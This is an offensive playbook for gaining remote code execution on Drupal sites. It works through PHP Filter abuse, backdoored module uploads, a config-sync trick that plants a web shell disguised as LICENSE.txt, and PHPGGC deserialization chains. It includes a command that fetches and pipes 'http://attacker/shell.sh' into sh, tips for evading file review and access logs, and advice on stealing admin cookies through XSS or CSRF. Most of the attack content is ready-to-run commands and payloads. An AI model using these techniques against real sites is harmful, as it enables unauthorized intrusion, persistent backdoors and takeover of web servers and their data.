# Drupal RCE Field Playbook

## PHP Filter Module (Drupal 7 and earlier)

**When to use:** Drupal ≤ 7.x, or any install where the PHP Filter module is already present and you hold admin access.

Preconditions: authenticated admin session; PHP Filter module present; a text format named "PHP code".

1. Confirm the module exists. A 403 (not 404) on the module path means present but listing denied.

```
curl -i http://drupal.local/modules/php
```

2. Enable it if present but disabled: Administration → Modules → check **PHP Filter** → Save configuration.

3. Create the payload node: Add content → Basic Page (or Article) → paste PHP backdoor → text format **PHP code** → Preview → Save. Put the format on the node body, not just preview.

4. Trigger execution by fetching the node.

```
curl http://drupal.local/node/3
```

5. Drupal 8+ ships without this module; enabling it via web UI is not possible in a default install — see the module-install technique below.

## Install PHP Filter Module via Admin UI

**When to use:** Drupal 8+ where you have admin rights and the update/discovery workflow still permits module installation.

Preconditions: admin session; the site can reach `ftp.drupal.org` from the server side or you upload the tarball manually; module install permitted under current policy.

1. Download the module tarball.

```
wget https://ftp.drupal.org/files/projects/php-8.x-1.1.tar.gz
```

2. Administration → Reports → Available updates → **Browse** → select the downloaded file → **Install**.

3. Verify the module is enabled; if listed but unchecked, enable it and save configuration.

4. Create the payload node: Content → Add content → Basic page → set text format to **PHP code** → Preview → Save.

5. Trigger it.

```
curl http://drupal.local/node/3
```

## Backdoored Module Install

**When to use:** You can host a modified module package and the target allows module upload via the installer.

Preconditions: admin session; `admin/modules/install` reachable; the module's own `.htaccess`/web server config permits direct access to the dropped file.

1. Download a real module archive and unpack it.

```
wget https://ftp.drupal.org/files/projects/turnstile-1.x.tar.gz
tar xzf turnstile-1.x.tar.gz
```

2. Add a PHP backdoor file inside the module directory, e.g. `turnstile/back.php`, that reads the command from a request parameter.

3. Permit direct access to that file by adding rewrite rules to the module's `.htaccess`:

```
RewriteEngine On RewriteBase /
```

4. Upload and install the modified package at the module installer.

```
curl -b session=ADMINCOOKIE -F "files[module][0]=[upload]=turnstile-modified.tar.gz;type=application/octet-stream" \
  https://target/admin/modules/install
```

5. Reach the dropped file directly and execute.

```
curl 'https://target/modules/turnstile/back.php?cmd=id'
```

## Configuration-Sync Backdoor (Media Library + .htaccess trick)

**When to use:** Drupal 9+ with Media/Media Library available, configuration synchronization enabled for your role, and write access to site files (Apache/PHP-FPM, `AllowOverride` permitting `.htaccess`).

Preconditions: admin session; Media and Media Library modules enabled; Configuration Synchronization (single export/import) accessible at `/admin/config/development/configuration/single/export` and `/admin/config/development/configuration/single/import`; web server honours per-directory `.htaccess`.

### Part 1 — Enable Media and Media Library

1. Open `/admin/modules`, enable **Media** and **Media Library**, save configuration.

### Part 2 — Patch configuration via single export/import

2. Export the two configuration entries:
   - `/admin/config/development/configuration/single/export` → `system.file.yml`
   - `/admin/config/development/configuration/single/import` for the media document field

3. Edit `system.file.yml` — allow insecure uploads.

```
...

allow_insecure_uploads: true

...
```

4. Edit `field.field.media.document.field_media_document.yml` — add `htaccess` to the allowed extensions.

```
...

file_directory: '[date:custom:Y]-[date:custom:m]'
file_extensions: 'htaccess txt rtf doc docx ppt pptx xls xlsx pdf odf odg odp ods odt fodt fods fodp fodg key numbers pages'

...
```

5. Import the modified configuration through the single-import form so it takes effect.

Note: `file_directory` also accepts a custom value; a traversal-capable directory can place the uploaded files outside the intended media path.

### Part 3 — Upload .htaccess, then payload

6. Upload the `.htaccess` that re-enables the PHP handler via the Add Document form at `/media/add/document`:

```

SetHandler application/x-httpd-php

# Vroum! Vroum!
# We reactivate PHP engines for all versions in order to be targetless.

php_flag engine on

php_flag engine on

php_flag engine on

```

7. Upload the web shell with the same Add Document form (`/media/add/document`), named `LICENSE.txt`. Blend it into a copy of the Drupal core licence text so a superficial file review does not flag it:

```
...

this License, you may choose any version ever published by the Free Software
Foundation.

10. If you wish to incorporate parts of the Program into other free
programs whose distribution conditions are different, write to the author

...
```

### Part 4 — Operate the shell

8. Fetch the shell without the expected cookie — you get a benign-looking response, and the access log shows only a `.txt` GET.

```
curl -i https://target/sites/default/files/YYYY-MM/LICENSE.txt
```

9. Set the cookie the shell expects; commands now execute.

```
curl -i -b 'SESSION_COOKIE_NAME=VALUE' \
  'https://target/sites/default/files/YYYY-MM/LICENSE.txt?cmd=id'
```

10. Rotate the shell name per target and delete the `.htaccess` after use.

## Field UI Render-Array Callback Injection

**When to use:** Drupal 11.4.9 (or earlier 11.4.x) where a contributed or custom module lets request/submission data set a field-UI table row's `#region_callback`.

Preconditions: authorized test; the module must provide a path from untrusted data to `#region_callback` — core's Manage Display form uses fixed callbacks and is admin-gated, so core alone is not an entry point.

1. Confirm version. On 11.4.10+, `FieldUiTable::tablePreRender()` reads `$row['region']['#value']`, validates it against defined regions, and falls back without calling the callback — no injection.
2. On ≤ 11.4.9, enumerate modules that build `field_ui_table` rows and determine whether user input can set `#region_callback`.
3. The callable receives one array argument, by reference — a plain string function name raises a `TypeError` and is not a working substitute; use a callable that accepts an array.
4. Treat callback control and PHP execution as separate claims: callback control alone does not imply RCE. For Apache upload-configuration routes to execution, use the configuration-sync technique above.
5. In the historical research the HTTP demonstrations relied on a synthetic writer module, not an identified public contributed-module entry point — do not assume a real-world reachable path without confirming one.

## Drupal Core Gadget Chain (SA-CORE-2024-007 / SA-CORE-2024-008)

**When to use:** A `unserialize()` sink on the target plus a Drupal core version in the vulnerable range — the chain itself is not directly exploitable.

Affected versions: Drupal 7.0–7.101, 8.x, 10.2.0–10.2.10, 10.3.0–10.3.8, early 11.x. Patched in 10.2.11 / 10.3.9 / 7.102.

Preconditions: an authorized code path that calls `unserialize()` on user input; PHPGGC with a Drupal chain (post SA-CORE-2024-008, ≥ Dec 2024).

1. Version the target.

```
curl -s https://target/core/lib/Drupal.php | head -20
curl -s https://target/core/CHANGELOG.txt | head -20
```

2. Find the deserialization sink. Search the codebase (or module inventory) for `unserialize(` and `Drupal\Component\Serialization\PhpSerialize::decode`; focus on POST/JSON endpoints and configuration import paths.
3. Generate the gadget payload.

```
./phpggc drupal/rce2 system 'id' > payload.ser
```

4. Deliver the serialized blob to the sink.

```
curl -X POST https://target/admin/config/some/module \
-d "serialized_setting=$(cat payload.ser)"
```

5. Trigger destruction (usually automatic at request end) and confirm execution.
6. Prefer deployments that skipped the security-update window; third-party DB drivers may need extra hardening.

## Contrib-Module Unsafe Deserialization → RCE

**When to use:** A site missing late-2024 contrib security updates (Mailjet SA-CONTRIB-2024-062, Eloqua SA-CONTRIB-2024-063) that provide the `unserialize()` sink required by the core gadget chain.

Preconditions: authenticated admin (the modules live under `/admin/config/...`); module present and unpatched; core chain usable.

1. Build the payload.

```
phpggc drupal/rce2 system 'bash -c "curl http://attacker/shell.sh|sh"' > p.ser
```

2. Import it through the module's import endpoint and observe deserialization.

```
curl -b session=ADMINCOOKIE \
-F "import=@p.ser" https://target/admin/config/eloqua/import
```

3. If the module deserializes the uploaded data, the gadget chain yields RCE.
4. To obtain the admin session cookie, chain with stored XSS or CSRF in the same application.
5. Swap the endpoint for the module's own admin path (e.g. the Mailjet module's import handler) when Eloqua is not installed.

## Technique Selection Matrix

| Technique | Version / precondition | Access | Outcome |
|---|---|---|---|
| PHP Filter module | Drupal ≤ 7, module present | Admin | RCE via node render |
| Module install via UI | Drupal 8+, install permitted | Admin | Enables PHP filter |
| Backdoored module | Installer reachable, `.htaccess` honoured | Admin | Direct PHP file |
| Config-sync + `.htaccess` | Media enabled, single import/export | Admin | RCE via uploaded `.txt` shell |
| Field UI callback | ≤ 11.4.9 + reachable `#region_callback` | Depends | Callback invocation |
| Core gadget chain | ≤ 10.2.10 / ≤ 10.3.8 / ≤ 7.101 + unserialize sink | Any | RCE |
| Contrib deserialization | Unpatched Mailjet/Eloqua + core chain | Admin | RCE |
